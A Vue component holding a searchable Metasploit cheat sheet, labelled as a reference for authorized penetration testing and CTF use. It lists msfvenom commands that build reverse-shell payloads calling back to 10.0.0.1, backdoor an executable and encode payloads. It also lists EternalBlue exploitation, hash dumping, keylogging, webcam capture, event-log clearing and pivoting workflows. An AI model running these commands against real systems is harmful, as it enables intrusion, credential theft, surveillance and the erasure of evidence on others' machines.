<script setup lang="ts">
import CheatsheetMemo from '../_cheatsheet/CheatsheetMemo.vue';
import type { CheatSection } from '../_cheatsheet/CheatsheetMemo.vue';

// Security-professional reference for authorized penetration testing and CTF use.
const sections: CheatSection[] = [
  {
    id: 'basic',
    title: 'Basic Commands',
    entries: [
      { command: 'msfconsole', description: 'Launch the Metasploit console (msfconsole -q for quiet).' },
      { command: 'help / ?', description: 'List all console commands.' },
      { command: 'version', description: 'Show framework version.' },
      { command: 'banner', description: 'Print a random banner with module counts.' },
      { command: 'connect <host> <port>', description: 'Netcat-like client from within msf.' },
      { command: 'spool /tmp/msf.log', description: 'Log all console output to a file.' },
      { command: 'sessions -l', description: 'List active sessions.' },
      { command: 'resource script.rc', description: 'Run a batch of commands from a resource file.' },
    ],
  },
  {
    id: 'modules',
    title: 'Search & Use Modules',
    entries: [
      { command: 'search type:exploit platform:windows smb', description: 'Search modules with filters.' },
      { command: 'search cve:2021-34527', description: 'Search by CVE (e.g. PrintNightmare).' },
      { command: 'use exploit/windows/smb/ms17_010_eternalblue', description: 'Select a module by full path.' },
      { command: 'use 0', description: 'Select a module by search result index.' },
      { command: 'info', description: 'Show details/options for the selected module.' },
      { command: 'show options', description: 'List required/optional settings.' },
      { command: 'show payloads', description: 'List payloads compatible with the module.' },
      { command: 'show targets', description: 'List target platforms/architectures.' },
      { command: 'back', description: 'Deselect the current module.' },
    ],
  },
  {
    id: 'msfvenom',
    title: 'Payload Generation (msfvenom)',
    entries: [
      { command: 'msfvenom -l payloads', description: 'List all available payloads.' },
      { command: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o s.exe', description: 'Windows reverse Meterpreter EXE.' },
      { command: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o s.elf', description: 'Linux reverse shell ELF.' },
      { command: 'msfvenom -p php/meterpreter_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f raw -o s.php', description: 'PHP Meterpreter payload.' },
      { command: 'msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=443 -e x86/shikata_ga_nai -i 5 -f exe -o e.exe', description: 'Encoded payload with iterations.' },
      { command: 'msfvenom -p ... -f python  /  -f csharp  /  -f psh', description: 'Output in various formats/languages.' },
      { command: 'msfvenom -x calc.exe -k -p windows/meterpreter/reverse_tcp LHOST=.. -f exe -o b.exe', description: 'Backdoor an existing executable (template).' },
    ],
  },
  {
    id: 'options',
    title: 'Exploit Options',
    entries: [
      { command: 'set RHOSTS 10.0.0.0/24', description: 'Set target host(s) (CIDR/range/file supported).' },
      { command: 'set RPORT 445', description: 'Set the target port.' },
      { command: 'set LHOST tun0', description: 'Set the listener host (interface name resolves to IP).' },
      { command: 'set PAYLOAD windows/x64/meterpreter/reverse_https', description: 'Choose the payload.' },
      { command: 'setg LHOST 10.0.0.1', description: 'Set a global option for all modules.' },
      { command: 'check', description: 'Safely check if the target is vulnerable.' },
      { command: 'exploit  /  run', description: 'Launch the exploit.' },
      { command: 'exploit -j -z', description: 'Run as a background job without interacting.' },
      { command: 'exploit -e x86/shikata_ga_nai', description: 'Run with a specific encoder.' },
    ],
  },
  {
    id: 'sessions',
    title: 'Session Management',
    entries: [
      { command: 'sessions -l', description: 'List sessions.' },
      { command: 'sessions -i 1', description: 'Interact with session 1.' },
      { command: 'sessions -k 1', description: 'Kill session 1 (-K kills all).' },
      { command: 'sessions -u 1', description: 'Upgrade a shell session to Meterpreter.' },
      { command: 'background  /  Ctrl+Z', description: 'Background the current session.' },
      { command: 'sessions -c "whoami" -i 1', description: 'Run a command in a session non-interactively.' },
      { command: 'handler -H 0.0.0.0 -P 4444 -p windows/x64/meterpreter/reverse_tcp', description: 'Quick standalone multi/handler.' },
    ],
  },
  {
    id: 'post',
    title: 'Post-Exploitation',
    entries: [
      { command: 'use post/multi/recon/local_exploit_suggester', description: 'Suggest privilege-escalation exploits.' },
      { command: 'run post/windows/gather/hashdump', description: 'Dump local SAM hashes.' },
      { command: 'run post/windows/gather/enum_logged_on_users', description: 'Enumerate logged-on users.' },
      { command: 'run post/multi/manage/shell_to_meterpreter', description: 'Upgrade a basic shell.' },
      { command: 'run post/windows/manage/migrate', description: 'Migrate into a more stable process.' },
      { command: 'loot  /  creds  /  notes', description: 'Review collected loot, credentials and notes.' },
    ],
  },
  {
    id: 'meterpreter',
    title: 'Meterpreter Commands',
    entries: [
      { command: 'sysinfo', description: 'Target OS / architecture / domain.' },
      { command: 'getuid', description: 'Current user context.' },
      { command: 'getsystem', description: 'Attempt local privilege escalation to SYSTEM.' },
      { command: 'hashdump', description: 'Dump password hashes (priv extension).' },
      { command: 'ps  /  migrate <pid>', description: 'List processes / migrate into one.' },
      { command: 'shell', description: 'Drop into a native system shell.' },
      { command: 'upload /local /remote   |   download /remote /local', description: 'Transfer files.' },
      { command: 'portfwd add -l 3389 -p 3389 -r 10.0.0.9', description: 'Local port forward through the session.' },
      { command: 'run autoroute -s 10.0.0.0/24', description: 'Pivot: add a route via the session.' },
      { command: 'screenshot  /  keyscan_start  /  webcam_snap', description: 'Collection modules.' },
      { command: 'clearev', description: 'Clear Windows event logs (noisy/destructive).' },
    ],
  },
  {
    id: 'database',
    title: 'Database Commands',
    entries: [
      { command: 'msfdb init', description: 'Initialise the PostgreSQL backing database.' },
      { command: 'db_status', description: 'Check database connectivity.' },
      { command: 'workspace -a engagement1', description: 'Create/switch a workspace.' },
      { command: 'db_nmap -sV 10.0.0.0/24', description: 'Run nmap and import results automatically.' },
      { command: 'db_import scan.xml', description: 'Import an external nmap XML.' },
      { command: 'hosts  /  services  /  vulns', description: 'Query discovered hosts, services and vulns.' },
      { command: 'creds', description: 'List captured credentials.' },
    ],
  },
  {
    id: 'workflows',
    title: 'Common Workflows',
    entries: [
      { command: 'use exploit/multi/handler; set PAYLOAD ...; set LHOST ...; exploit -j', description: 'Stand up a listener for an external payload.' },
      { command: 'db_nmap -sV <net>; search <service>; use <exploit>; set RHOSTS; check; exploit', description: 'Scan → identify → exploit pipeline.' },
      { command: 'sessions -u 1; sessions -i 2; getsystem; hashdump', description: 'Upgrade shell → escalate → dump hashes.' },
      { command: 'run autoroute -s <net>; use auxiliary/scanner/portscan/tcp; set RHOSTS <net>', description: 'Pivot then scan the internal network.' },
      { command: 'use post/multi/recon/local_exploit_suggester; set SESSION 1; run', description: 'Find a privesc path on a foothold.' },
    ],
  },
];
</script>

<template>
  <CheatsheetMemo :sections="sections" placeholder="Search Metasploit / msfvenom / Meterpreter…" />
</template>
